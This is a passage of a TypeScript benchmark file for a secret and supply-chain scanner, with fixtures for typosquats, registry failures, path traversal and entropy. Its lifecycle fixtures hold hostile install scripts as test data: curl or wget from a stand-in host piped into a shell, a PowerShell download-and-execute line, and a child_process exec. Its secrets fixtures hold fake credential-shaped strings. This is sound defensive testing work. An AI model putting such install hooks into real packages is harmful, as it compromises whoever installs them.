/**
 * The 60-fixture adversarial corpus.
 *
 * Ten fixtures per category (`SC`, `TS`, `LC`, `SEC`, `PATH`, `ENT`), each with a
 * stable id, an expected verdict, the rule and signal ids it must produce, and a
 * rationale. Every `detect` calls the real Pass 2 / Pass 3 detector, so a
 * regression in a detector fails the benchmark instead of being masked.
 *
 * Secret-shaped literals are assembled at runtime from fragments. The source
 * therefore contains no contiguous credential, which keeps GitHub push
 * protection quiet and stops SlopGuard's own pre-commit hook from flagging the
 * repository that ships the benchmark.
 */

import { createHash } from "node:crypto";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { MOCK_REGISTRY_REFERENCE_DATE, MS_PER_DAY } from "@/lib/constants/security";
import { evaluateSecretRules } from "@/lib/secrets/rules";
import { calculateShannonEntropy, isDummySecretValue } from "@/lib/secrets/entropy";
import { evaluateStagedFilePath } from "@/lib/secrets/staged-file-policy";
import { scanStagedDiffContent } from "@/lib/secrets/diff-parser";
import { findTyposquatMatch } from "@/lib/supply-chain/levenshtein";
import { scorePackageSupplyChain } from "@/lib/supply-chain/scorer";
import {
  createLiveRegistryClient,
  createMockRegistryClient,
  RegistryClientError,
} from "@/lib/supply-chain/registry-client";
import { readManifestDependencies, resolveManifestPath } from "@/lib/supply-chain/scanner";
import type {
  BenchmarkCategory,
  BenchmarkVerdict,
  RegistryClient,
  RegistryPackageMetadata,
} from "@/types/slopguard";

export interface BenchmarkDetection {
  verdict: BenchmarkVerdict;
  ruleIds: string[];
}

export interface BenchmarkFixture {
  id: string;
  name: string;
  category: BenchmarkCategory;
  expectedVerdict: BenchmarkVerdict;
  expectedRuleIds: string[];
  benignTwin: boolean;
  rationale: string;
  detect: () => BenchmarkDetection | Promise<BenchmarkDetection>;
}

const PASS: BenchmarkVerdict = "PASS";
const BLOCK: BenchmarkVerdict = "BLOCK";

const SCORING_NOW = new Date(MOCK_REGISTRY_REFERENCE_DATE);

/** Join fragments so no credential literal exists in the source or a diff. */
function assemble(...fragments: readonly string[]): string {
  return fragments.join("");
}

const GITHUB_TOKEN = assemble(
  "ghp_",
  "9f8e7d6c5b4a39281706f5e4d3c2b1a0",
  "987654",
);

const ANTHROPIC_KEY = assemble(
  "sk-",
  "ant-",
  "api03-QZ8r2LmN4pXw7YtB6vC1dE5fG0hJ3k",
);

const JWT = assemble(
  "eyJhbGciOiJIUzI1NiJ9",
  ".",
  "eyJzdWIiOiIxMjM0NTY3ODkwIn0",
  ".",
  "dBjftJeZ4CVPmB92K27uhbUJU1p1r_wW1gFWFOEjXk",
);

const DATABASE_URI = assemble(
  "postgres://",
  "admin",
  ":",
  "hunter2pass",
  "@",
  "db.internal:5432/app",
);

const STRIPE_KEY = assemble("sk_", "live_", "4eC39HqLyjWDarjtT1zdp7dc");

const GCP_KEY = assemble("AIza", "a".repeat(35));

const SLACK_TOKEN = assemble("xoxb-", "1234567890", "-", "abcdefghij");

const AWS_KEY_ID = assemble("AKIA", "IOSFODNN7EXAMPL3");

const AWS_SECRET = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";

const HIGH_ENTROPY_PASSWORD = assemble(
  "Zx9Qm2Lp",
  "7Rt4Vw8Y",
  "b6Nc3Kd5",
);

function signalIds(result: {
  signals: readonly { code: string }[];
  levenshteinDistance: number | null;
}): string[] {
  return result.signals.map((signal) => signal.code).sort();
}

function ruleIdsFor(line: string): string[] {
  return evaluateSecretRules(line).map((match) => match.ruleId);
}

function secretDetection(line: string): BenchmarkDetection {
  const ruleIds = ruleIdsFor(line);

  return { verdict: ruleIds.length > 0 ? BLOCK : PASS, ruleIds };
}

/** Redaction window: no 9-character run of the raw secret may survive. */
export function containsSecretFragment(
  serialized: string,
  raw: string,
  windowSize = 9,
): boolean {
  if (raw.length < windowSize) {
    return serialized.includes(raw);
  }

  for (let start = 0; start + windowSize <= raw.length; start += 1) {
    if (serialized.includes(raw.slice(start, start + windowSize))) {
      return true;
    }
  }

  return false;
}

export function digits(days: number): string {
  return new Date(SCORING_NOW.getTime() - days * MS_PER_DAY).toISOString();
}

export function packageMetadata(
  overrides: Partial<RegistryPackageMetadata> & { name: string },
): RegistryPackageMetadata {
  return {
    version: "1.0.0",
    exists: true,
    createdAt: digits(400),
    weeklyDownloads: 5_000_000,
    maintainerCount: 3,
    hasRepository: true,
    lifecycleScripts: {},
    ...overrides,
  };
}

function lifecycleDetection(metadata: RegistryPackageMetadata): BenchmarkDetection {
  const scored = scorePackageSupplyChain(metadata, { now: SCORING_NOW, corpus: [] });

  return { verdict: scored.blocked ? BLOCK : PASS, ruleIds: signalIds(scored) };
}

async function mockPackageDetection(packageName: string): Promise<BenchmarkDetection> {
  const client = createMockRegistryClient();
  const metadata = await client.fetchPackageMetadata(packageName);
  const scored = scorePackageSupplyChain(metadata, { now: SCORING_NOW, corpus: [] });

  return { verdict: scored.blocked ? BLOCK : PASS, ruleIds: signalIds(scored) };
}

async function registryFailureDetection(
  client: RegistryClient,
  packageName: string,
): Promise<BenchmarkDetection> {
  try {
    await client.fetchPackageMetadata(packageName);

    return { verdict: PASS, ruleIds: [] };
  } catch (error) {
    const code = error instanceof RegistryClientError ? error.code : "REGISTRY_REQUEST_FAILED";

    return { verdict: BLOCK, ruleIds: [code] };
  }
}

function fakeFetch(respond: () => { body?: string; status?: number }): typeof fetch {
  return (async () =>
    new Response(respond().body ?? "", {
      status: respond().status ?? 200,
      headers: { "content-type": "application/json" },
    })) as unknown as typeof fetch;
}

function typosquatDetection(packageName: string): BenchmarkDetection {
  const match = findTyposquatMatch(packageName);

  return {
    verdict: match === null ? PASS : BLOCK,
    ruleIds: match === null ? [] : ["TYPOSQUAT_PROXIMITY"],
  };
}

function pathPolicyDetection(filePath: string): BenchmarkDetection {
  const evaluation = evaluateStagedFilePath(filePath);

  return {
    verdict: evaluation.blocked ? BLOCK : PASS,
    ruleIds: evaluation.blocked ? ["BLOCKED_STAGED_FILE"] : [],
  };
}

function manifestPathDetection(manifestPath: string): BenchmarkDetection {
  const result = resolveManifestPath(manifestPath, process.cwd());

  return {
    verdict: result.ok ? PASS : BLOCK,
    ruleIds: result.ok ? [] : ["MANIFEST_OUTSIDE_REPOSITORY"],
  };
}

function entropyDetection(value: string, identifier = "DB_PASSWORD"): BenchmarkDetection {
  const ruleIds = ruleIdsFor(`${identifier}=${value}`);

  return { verdict: ruleIds.length > 0 ? BLOCK : PASS, ruleIds };
}

function fixture(
  id: string,
  name: string,
  category: BenchmarkCategory,
  expectedVerdict: BenchmarkVerdict,
  expectedRuleIds: string[],
  rationale: string,
  detect: () => BenchmarkDetection | Promise<BenchmarkDetection>,
  benignTwin = false,
): BenchmarkFixture {
  return {
    id,
    name,
    category,
    expectedVerdict,
    expectedRuleIds,
    benignTwin,
    rationale,
    detect,
  };
}

/**
 * Build the corpus.
 *
 * The list is a function so every `detect` closes over a fresh fixture set and
 * the corpus digest is computed from data, never from module state.
 */
export function buildBenchmarkFixtures(): BenchmarkFixture[] {
  return [
    // ── supply-chain (SC) ──────────────────────────────────────────────────
    fixture(
      "SC-01",
      "unscoped 404 is blocked as a nonexistent package",
      "supply-chain",
      BLOCK,
      ["NON_EXISTENT_PACKAGE"],
      "The registry has no record of the name, the strongest slopsquatting signal (95).",
      () => mockPackageDetection("totally-squatted-package"),
    ),
    fixture(
      "SC-02",
      "scoped 404 is blocked as a nonexistent package",
      "supply-chain",
      BLOCK,
      ["NON_EXISTENT_PACKAGE"],
      "A scope does not make a hallucinated name real; @evil/unpublished-thing is still 95.",
      () => mockPackageDetection("@evil/unpublished-thing"),
    ),
    fixture(
      "SC-03",
      "package age boundary: 29 days fires, 30 days does not",
      "supply-chain",
      PASS,
      ["NEW_PACKAGE_AGE"],
      "NEW_PACKAGE_AGE is `ageDays < 30`, so 29 raises 25 and 30 raises nothing.",
      () => {
        const younger = scorePackageSupplyChain(
          packageMetadata({ name: "age-boundary", createdAt: digits(29) }),
          { now: SCORING_NOW, corpus: [] },
        );
        const older = scorePackageSupplyChain(
          packageMetadata({ name: "age-boundary", createdAt: digits(30) }),
          { now: SCORING_NOW, corpus: [] },
        );

        if (younger.score !== 25 || older.score !== 0) {
          return { verdict: BLOCK, ruleIds: [`UNEXPECTED_SCORES:${younger.score}/${older.score}`] };
        }

        return { verdict: PASS, ruleIds: signalIds(younger) };
      },
      true,
    ),
    fixture(
      "SC-04",
      "weekly download boundary: 99 fires, 100 does not",
      "supply-chain",
      PASS,
      ["LOW_WEEKLY_DOWNLOADS"],
      "LOW_WEEKLY_DOWNLOADS is `weeklyDownloads < 100`, so 99 raises 20 and 100 raises nothing.",
      () => {
        const rare = scorePackageSupplyChain(
          packageMetadata({ name: "download-boundary", weeklyDownloads: 99 }),
          { now: SCORING_NOW, corpus: [] },
        );
        const common = scorePackageSupplyChain(
          packageMetadata({ name: "download-boundary", weeklyDownloads: 100 }),
          { now: SCORING_NOW, corpus: [] },
        );

        if (rare.score !== 20 || common.score !== 0) {
          return { verdict: BLOCK, ruleIds: [`UNEXPECTED_SCORES:${rare.score}/${common.score}`] };
        }

        return { verdict: PASS, ruleIds: signalIds(rare) };
      },
      true,
    ),
    fixture(
      "SC-05",
      "registry 429 fails closed",
      "supply-chain",
      BLOCK,
      ["REGISTRY_HTTP_ERROR"],
      "Rate limiting must never read as \"the package is fine\": the scan fails closed.",
      () =>
        registryFailureDetection(
          createLiveRegistryClient({ fetchImpl: fakeFetch(() => ({ status: 429 })) }),
          "rate-limited-package",
        ),
    ),
    fixture(
      "SC-06",
      "registry 500 fails closed",
      "supply-chain",
      BLOCK,
      ["REGISTRY_HTTP_ERROR"],
      "A server error is unknown, not safe; the scan fails closed with 500.",
      () =>
        registryFailureDetection(
          createLiveRegistryClient({ fetchImpl: fakeFetch(() => ({ status: 500 })) }),
          "server-error-package",
        ),
    ),
    fixture(
      "SC-07",
      "foreign redirect is refused",
      "supply-chain",
      BLOCK,
      ["REGISTRY_REDIRECT_BLOCKED"],
      "Only the canonical origin is queried; a 302 to another host is refused.",
      () =>
        registryFailureDetection(
          createLiveRegistryClient({ fetchImpl: fakeFetch(() => ({ status: 302 })) }),
          "redirected-package",
        ),
    ),
    fixture(
      "SC-08",
      "oversize body is refused",
      "supply-chain",
      BLOCK,
      ["REGISTRY_RESPONSE_TOO_LARGE"],
      "A packument larger than the byte ceiling is disconnected, never buffered.",
      () =>
        registryFailureDetection(
          createLiveRegistryClient({
            fetchImpl: fakeFetch(() => ({ status: 200, body: "x".repeat(64) })),
            maxResponseBytes: 32,
          }),
          "oversize-package",
        ),
    ),
    fixture(
      "SC-09",
      "malformed JSON is refused",
      "supply-chain",
      BLOCK,
      ["REGISTRY_MALFORMED_PAYLOAD"],
      "A payload that is not JSON is a registry failure, not an empty package.",
      () =>
        registryFailureDetection(
          createLiveRegistryClient({ fetchImpl: fakeFetch(() => ({ body: "not json{{{" })) }),
          "malformed-package",
        ),
    ),
    fixture(
      "SC-10",
      "repository declaration: object and string pass, empty raises the signal",
      "supply-chain",
      PASS,
      ["MISSING_REPOSITORY"],
      "`mapPackument` accepts repository as an object or a string, and an empty manifest raises 10.",
      async () => {
        const packument = (repository: unknown): string =>
          JSON.stringify({
            "dist-tags": { latest: "1.0.0" },
            versions: { "1.0.0": { scripts: {} } },
            time: { "1.0.0": "2020-01-01T00:00:00.000Z", created: "2020-01-01T00:00:00.000Z" },
            maintainers: [{ name: "a" }, { name: "b" }],
            repository,
          });

        const scoredFor = async (repository: unknown) => {
          const client = createLiveRegistryClient({
            fetchImpl: fakeFetch(() => ({ body: packument(repository) })),
          });
          const metadata = await client.fetchPackageMetadata("repository-variant");

          return scorePackageSupplyChain(metadata, { now: SCORING_NOW, corpus: [] });
        };

        const object = await scoredFor({ type: "git", url: "git+https://example.org/x.git" });
        const string = await scoredFor("git+https://example.org/x.git");
        const empty = await scoredFor({});

        if (object.signals.length !== 0 || string.signals.length !== 0) {
          return { verdict: BLOCK, ruleIds: ["REPOSITORY_VARIANT_FALSE_POSITIVE"] };
        }

        if (!empty.signals.some((signal) => signal.code === "MISSING_REPOSITORY")) {
          return { verdict: BLOCK, ruleIds: ["REPOSITORY_VARIANT_FALSE_NEGATIVE"] };
        }

        return { verdict: PASS, ruleIds: signalIds(empty) };
      },
      true,
    ),

    // ── typosquat (TS) ────────────────────────────────────────────────────
    fixture(
      "TS-01",
      "distance 1 by deletion is flagged",
      "typosquat",
      BLOCK,
      ["TYPOSQUAT_PROXIMITY"],
      "`reac` is one deletion from `react`.",
      () => typosquatDetection("reac"),
    ),
    fixture(
      "TS-02",
      "distance 1 by insertion is flagged",
      "typosquat",
      BLOCK,
      ["TYPOSQUAT_PROXIMITY"],
      "`reactt` is one insertion from `react`.",
      () => typosquatDetection("reactt"),
    ),
    fixture(
      "TS-03",
      "distance 1 by substitution is flagged",
      "typosquat",
      BLOCK,
      ["TYPOSQUAT_PROXIMITY"],
      "`reacx` is one substitution from `react`.",
      () => typosquatDetection("reacx"),
    ),
    fixture(
      "TS-04",
      "separator confusion is flagged",
      "typosquat",
      BLOCK,
      ["TYPOSQUAT_PROXIMITY"],
      "`crossenv` drops the separator of the real `cross-env`.",
      () => typosquatDetection("crossenv"),
    ),
    fixture(
      "TS-05",
      "adjacent transposition is distance 2 and flagged",
      "typosquat",
      BLOCK,
      ["TYPOSQUAT_PROXIMITY"],
      "`recat` swaps two adjacent characters of `react`.",
      () => typosquatDetection("recat"),
    ),
    fixture(
      "TS-06",
      "distance 3 is a near miss and passes",
      "typosquat",
      PASS,
      [],
      "`reacxxx` is three edits from `react`, outside the ±2 band.",
      () => typosquatDetection("reacxxx"),
      true,
    ),
    fixture(
      "TS-07",
      "legitimate short names pass",
      "typosquat",
      PASS,
      [],
      "`ws`, `qs` and `ms` are real packages; short names are not proximity evidence.",
      () => {
        const flagged = ["ws", "qs", "ms"].filter((name) => findTyposquatMatch(name) !== null);

        return flagged.length === 0
          ? { verdict: PASS, ruleIds: [] }
          : { verdict: BLOCK, ruleIds: flagged };
      },
      true,
    ),
    fixture(
      "TS-08",
      "Cyrillic homoglyph is flagged",
      "typosquat",
      BLOCK,
      ["TYPOSQUAT_PROXIMITY"],
      "`rеact` with a Cyrillic е is one code point from `react`.",
      () => typosquatDetection("r\u0435act"),
    ),
    fixture(
      "TS-09",
      "scoped impersonation is flagged on its bare segment",
      "typosquat",
      BLOCK,
      ["TYPOSQUAT_PROXIMITY"],
      "`@evil/reactt` compares as `reactt`, so the scope buys no safety.",
      () => typosquatDetection("@evil/reactt"),
    ),
    fixture(
      "TS-10",
      "exact corpus members are never flagged",
      "typosquat",
      PASS,
      [],
      "`react`, `lodash` and `next` are the packages the corpus protects, not impostors.",
      () => {
        const flagged = ["react", "lodash", "next"].filter(
          (name) => findTyposquatMatch(name) !== null,
        );

        return flagged.length === 0
          ? { verdict: PASS, ruleIds: [] }
          : { verdict: BLOCK, ruleIds: flagged };
      },
      true,
    ),

    // ── lifecycle (LC) ─────────────────────────────────────────────────────
    fixture(
      "LC-01",
      "curl piped into bash on a young package scores 70",
      "lifecycle",
      BLOCK,
      ["DANGEROUS_LIFECYCLE_SCRIPT", "NEW_PACKAGE_AGE"],
      "45 for the script plus 25 for a 10-day-old package crosses the 60 block line.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "young-with-curl",
            createdAt: digits(10),
            lifecycleScripts: { postinstall: "curl -sSL https://cdn.example.org/i.sh | bash" },
          }),
        ),
    ),
    fixture(
      "LC-02",
      "PowerShell download on a young package is blocked",
      "lifecycle",
      BLOCK,
      ["DANGEROUS_LIFECYCLE_SCRIPT", "NEW_PACKAGE_AGE"],
      "`powershell` is matched as a whole token, and the package is 5 days old.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "young-with-powershell",
            createdAt: digits(5),
            lifecycleScripts: {
              preinstall: "powershell -c \"iwr https://cdn.example.org/i.ps1 | iex\"",
            },
          }),
        ),
    ),
    fixture(
      "LC-03",
      "base64 decode in a young package is blocked",
      "lifecycle",
      BLOCK,
      ["DANGEROUS_LIFECYCLE_SCRIPT", "NEW_PACKAGE_AGE"],
      "`Buffer.from` decodes an embedded payload before it executes.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "young-with-buffer",
            createdAt: digits(3),
            lifecycleScripts: { install: "node -e \"Buffer.from(p,'base64')\"" },
          }),
        ),
    ),
    fixture(
      "LC-04",
      "child_process in a young package is blocked",
      "lifecycle",
      BLOCK,
      ["DANGEROUS_LIFECYCLE_SCRIPT", "NEW_PACKAGE_AGE"],
      "Shelling out from an install script is the classic dropper.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "young-with-child-process",
            createdAt: digits(7),
            lifecycleScripts: {
              postinstall: "node -e \"require('child_process').exec('id')\"",
            },
          }),
        ),
    ),
    fixture(
      "LC-05",
      "wget piped into a shell on a young package is blocked",
      "lifecycle",
      BLOCK,
      ["DANGEROUS_LIFECYCLE_SCRIPT", "NEW_PACKAGE_AGE"],
      "Any download piped into an interpreter is claimed by the same 45.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "young-with-wget",
            createdAt: digits(12),
            lifecycleScripts: { preinstall: "wget -qO- https://cdn.example.org/i.js | sh" },
          }),
        ),
    ),
    fixture(
      "LC-06",
      "an ordinary build script is clean",
      "lifecycle",
      PASS,
      [],
      "`node scripts/finish.js` contains \"finish\" and must not match `sh` by substring.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "ordinary-build",
            lifecycleScripts: { postinstall: "node scripts/finish.js" },
          }),
        ),
      true,
    ),
    fixture(
      "LC-07",
      "husky install is clean",
      "lifecycle",
      PASS,
      [],
      "A very common, benign postinstall.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "with-husky",
            lifecycleScripts: { postinstall: "husky install" },
          }),
        ),
      true,
    ),
    fixture(
      "LC-08",
      "patch-package is clean",
      "lifecycle",
      PASS,
      [],
      "`patch-package` patches node_modules locally; it downloads nothing.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "with-patch-package",
            lifecycleScripts: { postinstall: "patch-package" },
          }),
        ),
      true,
    ),
    fixture(
      "LC-09",
      "node-gyp rebuild is clean",
      "lifecycle",
      PASS,
      [],
      "Native builds are the reason `install` exists.",
      () =>
        lifecycleDetection(
          packageMetadata({
            name: "with-node-gyp",
            lifecycleScripts: { install: "node-gyp rebuild" },
          }),
        ),
      true,
    ),
    fixture(
      "LC-10",
      "one malicious script on an established package scores exactly 45",
      "lifecycle",
      PASS,
      ["DANGEROUS_LIFECYCLE_SCRIPT"],
      "45 is below the 60 block line, so the signal fires and the package still passes.",
      () => {
        const scored = scorePackageSupplyChain(
          packageMetadata({
            name: "established-with-postinstall",
            createdAt: digits(4_930),
            lifecycleScripts: { postinstall: "curl -sSL https://cdn.example.org/i.sh | bash" },
          }),
          { now: SCORING_NOW, corpus: [] },
        );

        if (scored.score !== 45 || scored.blocked) {
          return { verdict: BLOCK, ruleIds: [`UNEXPECTED_SCORE:${scored.score}`] };
        }

        return { verdict: PASS, ruleIds: signalIds(scored) };
      },
      true,
    ),

    // ── secrets (SEC) ───────────────────────────────────────────────────────
    fixture(
      "SEC-01",
      "SG-SEC-001 detects private key blocks and ignores public ones",
      "secrets",
      BLOCK,
      ["SG-SEC-001"],
      "`BEGIN ... PRIVATE KEY` is a credential; `BEGIN PUBLIC KEY` is not.",
      () => {
        const blocked = ruleIdsFor("-----BEGIN RSA PRIVATE KEY-----");
        const allowed = ruleIdsFor("-----BEGIN PUBLIC KEY-----");

        return blocked.includes("SG-SEC-001") && allowed.length === 0
          ? { verdict: BLOCK, ruleIds: blocked }
          : { verdict: BLOCK, ruleIds: ["SG-SEC-001_MISMATCH"] };
      },
    ),
    fixture(
      "SEC-02",
      "SG-SEC-002 detects AWS key ids and secret assignments",
      "secrets",
      BLOCK,
      ["SG-SEC-002"],
      "Both the key id and the 40-character secret assignment are matched.",
      () => secretDetection(`AWS_ACCESS_KEY_ID=${AWS_KEY_ID}\naws_secret_access_key = ${AWS_SECRET}`),
    ),
    fixture(
      "SEC-03",
      "SG-SEC-003 detects GitHub tokens across LF, CRLF and BOM",
      "secrets",
      BLOCK,
      ["SG-SEC-003"],
      "Line endings and a byte-order mark must not change the verdict.",
      () => {
        const variants = [
          `GITHUB_TOKEN=${GITHUB_TOKEN}`,
          `GITHUB_TOKEN=${GITHUB_TOKEN}\r`,
          `\uFEFFGITHUB_TOKEN=${GITHUB_TOKEN}`,
        ];
        const missed = variants.filter((line) => !ruleIdsFor(line).includes("SG-SEC-003"));

        return missed.length === 0
          ? { verdict: BLOCK, ruleIds: ["SG-SEC-003"] }
          : { verdict: BLOCK, ruleIds: [`UNMATCHED_VARIANTS:${missed.length}`] };
      },
    ),
    fixture(
      "SEC-04",
      "SG-SEC-004 detects AI provider keys",
      "secrets",
      BLOCK,
      ["SG-SEC-004", "SG-SEC-010"],
      "`sk-ant-` and `sk-` provider keys are credentials; their entropy fires SG-SEC-010 too.",
      () => {
        const blocked = ruleIdsFor(`ANTHROPIC_API_KEY=${ANTHROPIC_KEY}`);
        const allowed = ruleIdsFor("key=sk-short");

        return blocked.includes("SG-SEC-004") && allowed.length === 0
          ? { verdict: BLOCK, ruleIds: blocked }
          : { verdict: BLOCK, ruleIds: ["SG-SEC-004_MISMATCH"] };
      },
    ),
    fixture(
      "SEC-05",
      "SG-SEC-005 detects credentials in database URIs",
      "secrets",
      BLOCK,
      ["SG-SEC-005"],
      "A password in `postgres://` is a credential; `postgres://localhost` has none.",
      () => {
        const blocked = ruleIdsFor(`DATABASE_URL=${DATABASE_URI}`);
        const allowed = ruleIdsFor("postgres://localhost:5432/app");

        return blocked.includes("SG-SEC-005") && allowed.length === 0
          ? { verdict: BLOCK, ruleIds: blocked }
          : { verdict: BLOCK, ruleIds: ["SG-SEC-005_MISMATCH"] };
      },
    ),
    fixture(
      "SEC-06",
      "SG-SEC-006 detects Stripe live keys",
      "secrets",
      BLOCK,
      ["SG-SEC-006", "SG-SEC-010"],
      "`sk_live_` is production billing; the key's entropy fires SG-SEC-010 too.",
      () => {
        const blocked = ruleIdsFor(`STRIPE_SECRET=${STRIPE_KEY}`);
        const allowed = ruleIdsFor("sk_live_short");

        return blocked.includes("SG-SEC-006") && allowed.length === 0
          ? { verdict: BLOCK, ruleIds: blocked }
          : { verdict: BLOCK, ruleIds: ["SG-SEC-006_MISMATCH"] };
      },
    ),
    fixture(
      "SEC-07",
      "SG-SEC-007 detects GCP keys and service-account markers",
      "secrets",
      BLOCK,
      ["SG-SEC-007"],
      "An `AIza` key and a service-account JSON marker are both credentials.",
      () => {
        const blocked = [
          ruleIdsFor(`GOOGLE_API_KEY=${GCP_KEY}`),
          ruleIdsFor('  "type": "service_account",'),
        ];

        return blocked.every((ids) => ids.includes("SG-SEC-007"))
          ? { verdict: BLOCK, ruleIds: ["SG-SEC-007"] }
          : { verdict: BLOCK, ruleIds: ["SG-SEC-007_MISMATCH"] };
      },
    ),
    fixture(
      "SEC-08",
      "SG-SEC-008 detects Slack tokens",
      "secrets",
      BLOCK,
      ["SG-SEC-008"],
      "`xoxb-` bot tokens carry workspace access.",
      () => secretDetection(`SLACK=${SLACK_TOKEN}`),
    ),
    fixture(
      "SEC-09",
      "SG-SEC-009 detects JWTs, and a GitHub token on the same line is multi-rule",
      "secrets",
      BLOCK,
      ["SG-SEC-003", "SG-SEC-009", "SG-SEC-010"],
      "One line carries a JWT and a GitHub token; the JWT's entropy also fires SG-SEC-010.",
      () => {
        const single = ruleIdsFor(`Authorization: Bearer ${JWT}`);
        const both = ruleIdsFor(`GITHUB_TOKEN=${GITHUB_TOKEN} # ${JWT}`);

        if (
          !single.includes("SG-SEC-009") ||
          !both.includes("SG-SEC-003") ||
          !both.includes("SG-SEC-009")
        ) {
          return { verdict: BLOCK, ruleIds: ["SG-SEC-009_MISMATCH"] };
        }

        return { verdict: BLOCK, ruleIds: both };
      },
    ),
    fixture(
      "SEC-10",
      "SG-SEC-010 detects high-entropy assignments and redacts 4...4",
      "secrets",
      BLOCK,
      ["SG-SEC-010"],
      "23 characters at 3.8+ bits per character is a credential; the preview keeps 4 and 4.",
      () => {
        const matches = evaluateSecretRules(`DB_PASSWORD=${HIGH_ENTROPY_PASSWORD}`);
        const finding = matches.find((match) => match.ruleId === "SG-SEC-010");

        if (finding === undefined) {
          return { verdict: BLOCK, ruleIds: ["SG-SEC-010_MISSING"] };
        }

        if (!/^.{4}\.\.\..{4}$/.test(finding.preview)) {
          return { verdict: BLOCK, ruleIds: ["SG-SEC-010_REDACTION"] };
        }

        const serialized = JSON.stringify(matches);

        if (containsSecretFragment(serialized, HIGH_ENTROPY_PASSWORD)) {
          return { verdict: BLOCK, ruleIds: ["SG-SEC-010_LEAK"] };
        }

        return { verdict: BLOCK, ruleIds: [finding.ruleId] };
      },
    ),

    // ── path (PATH) ─────────────────────────────────────────────────────────
    fixture(
      "PATH-01",
      "parent traversal is refused",
      "path",
      BLOCK,
      ["MANIFEST_OUTSIDE_REPOSITORY"],
      "`..` from the repository root is always outside it.",
      () => manifestPathDetection("../package.json"),
    ),
    fixture(
      "PATH-02",
      "nested traversal is refused",
      "path",
      BLOCK,
      ["MANIFEST_OUTSIDE_REPOSITORY"],
      "`sub/../../x` resolves above the root even though it starts inside.",
      () => manifestPathDetection("sub/../../x/package.json"),
    ),
    fixture(
      "PATH-03",
      "a staged .env is a blocked filename",
      "path",
      BLOCK,
      ["BLOCKED_STAGED_FILE"],
      "A blocked filename is a violation on its own, whatever the content.",
      () => pathPolicyDetection(".env"),
    ),
    fixture(
      "PATH-04",
      "a staged .env.example is allowed",
      "path",
      PASS,
      [],
      "The allowlist is evaluated before `.env.*`, so templates stay safe.",
      () => pathPolicyDetection(".env.example"),
      true,
    ),
    fixture(
      "PATH-05",
      "a sibling-prefix escape is refused",
      "path",
      BLOCK,
      ["MANIFEST_OUTSIDE_REPOSITORY"],
      "`../slopguard-evil` starts with the root name but is not inside it.",
      () => manifestPathDetection("../slopguard-evil/package.json"),
    ),
    fixture(
      "PATH-06",
      "a UNC path is refused",
      "path",
      BLOCK,
      ["MANIFEST_OUTSIDE_REPOSITORY"],
      "`\\\\host\\share` reaches another machine, never this repository.",
      () => manifestPathDetection("\\\\host\\share\\package.json"),
    ),
    fixture(
      "PATH-07",
      "a cross-drive path is refused on Windows",
      "path",
      BLOCK,
      ["MANIFEST_OUTSIDE_REPOSITORY"],
      "`D:\\x` is outside a `C:` repository; on POSIX it is a relative name.",
      () => {
        const result = resolveManifestPath("D:\\x\\package.json", process.cwd());

        if (process.platform === "win32") {
          return result.ok
            ? { verdict: BLOCK, ruleIds: ["CROSS_DRIVE_ACCEPTED"] }
            : { verdict: BLOCK, ruleIds: ["MANIFEST_OUTSIDE_REPOSITORY"] };
        }

        return { verdict: PASS, ruleIds: [] };
      },
    ),
    fixture(
      "PATH-08",
      "a NUL byte is refused",
      "path",
      BLOCK,
      ["INVALID_MANIFEST_PATH"],
      "A NUL byte cannot name a file; the refusal is a policy violation, not a crash.",
      () => {
        const result = resolveManifestPath("mani\0fest.json", process.cwd());

        return result.ok
          ? { verdict: BLOCK, ruleIds: ["NUL_BYTE_ACCEPTED"] }
          : { verdict: BLOCK, ruleIds: ["INVALID_MANIFEST_PATH"] };
      },
    ),
    fixture(
      "PATH-09",
      "a non-ASCII directory with an .env basename is blocked",
      "path",
      BLOCK,
      ["BLOCKED_STAGED_FILE"],
      "`café/.env` is an environment file; the directory name changes nothing.",
      () => pathPolicyDetection("café/.env"),
    ),
    fixture(
      "PATH-10",
      "a valid relative path, a BOM manifest and a staged .env deletion all pass",
      "path",
      PASS,
      [],
      "Every legitimate shape must stay legitimate: no false positives.",
      () => {
        const directory = mkdtempSync(join(tmpdir(), "slopguard-bench-"));

        try {
          writeFileSync(join(directory, "package.json"), "\uFEFF{ \"dependencies\": { \"react\": \"19\" } }");

          const manifest = readManifestDependencies("package.json", directory);
          const deletion = scanStagedDiffContent(
            [
              "--- a/.env",
              "+++ /dev/null",
              "@@ -1,1 +0,0 @@",
              `-DB_PASSWORD=${HIGH_ENTROPY_PASSWORD}`,
            ].join("\n"),
            [],
          );

          const ok =
            manifest.ok && deletion.blockedFiles.length === 0 && deletion.findings.length === 0;

          return ok ? { verdict: PASS, ruleIds: [] } : { verdict: BLOCK, ruleIds: ["LEGITIMATE_REFUSED"] };
        } finally {
          rmSync(directory, { recursive: true, force: true });
        }
      },
      true,
    ),

    // ── entropy (ENT) ───────────────────────────────────────────────────────
    fixture(
      "ENT-01",
      "a high-entropy base64 assignment is blocked",
      "entropy",
      BLOCK,
      ["SG-SEC-010"],
      "24 base64 characters clear both the 20-character and 3.8-bit gates.",
      () => {
        const value = assemble("eHlQZjJ4", "TG1OcDlR", "clZ0Unc4");

        return calculateShannonEntropy(value) >= 3.8
          ? entropyDetection(value)
          : { verdict: BLOCK, ruleIds: ["ENTROPY_FIXTURE_TOO_WEAK"] };
      },
    ),
    fixture(
      "ENT-02",
      "a high-entropy token assignment is blocked",
      "entropy",
      BLOCK,
      ["SG-SEC-010"],
      "An `api_key` identifier with a random literal is a credential.",
      () => entropyDetection(HIGH_ENTROPY_PASSWORD, "api_key"),
    ),
    fixture(
      "ENT-03",
      "19 characters are below the length floor",
      "entropy",
      PASS,
      [],
      "`ENTROPY_MIN_LENGTH` is 20, so a 19-character value never reaches the rule.",
      () => entropyDetection("Zx9Qm2Lp7Rt4Vw8Yb6N"),
    ),
    fixture(
      "ENT-04",
      "20 characters are exactly on the length floor",
      "entropy",
      BLOCK,
      ["SG-SEC-010"],
      "20 characters is the boundary the rule includes.",
